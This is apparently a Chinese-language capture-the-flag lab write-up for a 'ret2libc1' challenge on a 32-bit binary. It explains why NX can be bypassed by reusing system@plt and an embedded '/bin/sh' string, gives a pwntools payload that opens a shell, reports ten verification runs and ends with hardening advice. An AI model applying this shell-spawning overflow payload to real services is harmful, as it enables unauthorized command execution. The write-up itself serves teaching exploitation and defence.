# 04 ret2libc1（直接复用 system@plt 与程序内 /bin/sh）

## 1. 适用条件与二进制保护面

本题动态链接、NX 开启，无法执行注入代码，但程序自身已经调用过 `system`，其 PLT 桩地址固定（No PIE）；同时二进制内存在 `"/bin/sh"` 字符串。因此无需任何信息泄露即可完成 ret2libc，是 ret2libc 家族中条件最理想的一档。

checksec：

```text
Arch: i386-32-little  RELRO: Partial RELRO  Stack Canary: No canary found
NX: NX enabled        PIE: No PIE (0x8048000)
```

源码中存在合法调用 `system("/bin/sh")`（演示/功能代码），这保证 `system` 已进入 `.rel.plt` 且 PLT 桩可直接使用。

## 2. 原理

Linux 动态链接中，调用外部函数实际先跳到 PLT 桩；首次调用经 GOT/linker 解析后回填。无论 GOT 是否已解析，跳到 `system@plt` 都能正确进入 `system`。i386 cdecl 调用约定下，参数在栈上依次排列，函数 `ret` 时还会弹出一个返回地址，因此栈帧需要：

```text
system 入口地址 | system 的返回地址(占位 dummy) | 第1个参数(指向 "/bin/sh")
```

## 3. 地址解析（全部动态）

- `system_plt = elf.plt['system']`（样例 `0x8049060`）；
- `binsh = next(elf.search(b'/bin/sh\x00'))`（样例 `0x804a008`）；
- 不引用任何绝对 libc 地址，故不依赖 libc 基址，天然免疫 ASLR 对 libc 的随机化（PLT 与程序内字符串在 No PIE 下地址固定）。

构造：

```python
payload = b'A'*108 + p32(system_plt) + p32(0xdeadbeef) + p32(binsh)
```

其中 `0xdeadbeef` 是 `system` 的返回地址占位——取得 shell 后该值不会被使用，仅用于平衡 cdecl 栈帧；报告中说明其作用，避免读者误以为是魔法数。

## 4. 栈帧布局

```text
高地址  参数1: ptr "/bin/sh" (0x804a008)
       返址占位: 0xdeadbeef
低地址  EIP -> system@plt (0x8049060)
       (其下为 108 字节填充)
```

## 5. 结果与验证

2026 年 11 月 30 日最后一轮共运行 10 次，ASLR 设置为 2。[本轮汇总](../evidence_runs/summary_20261130_162731.log)按实验脚本退出状态记为 10/10。逐次核对[分题明细](../evidence_runs/04_ret2libc1.log)，其中 9 次同时记录了本次运行标记和用户身份回显；第 6 次有成功提示，未见这两项输出，记为未确认。

记录位置：第 1 次的两项输出在第 17–18 行；第 6 次的记录在第 106–124 行。

## 6. 小结

本题说明 NX 并非万能：当程序已暴露危险函数且自带命令字符串时，攻击者无需泄露、无需注入即可 ROP 到 libc 功能。防御上应遵循最小权限，移除不必要的 `system`/`exec*` 调用、避免内置敏感字符串，并启用 Full RELRO、栈金丝雀、PIE+ASLR 形成纵深。
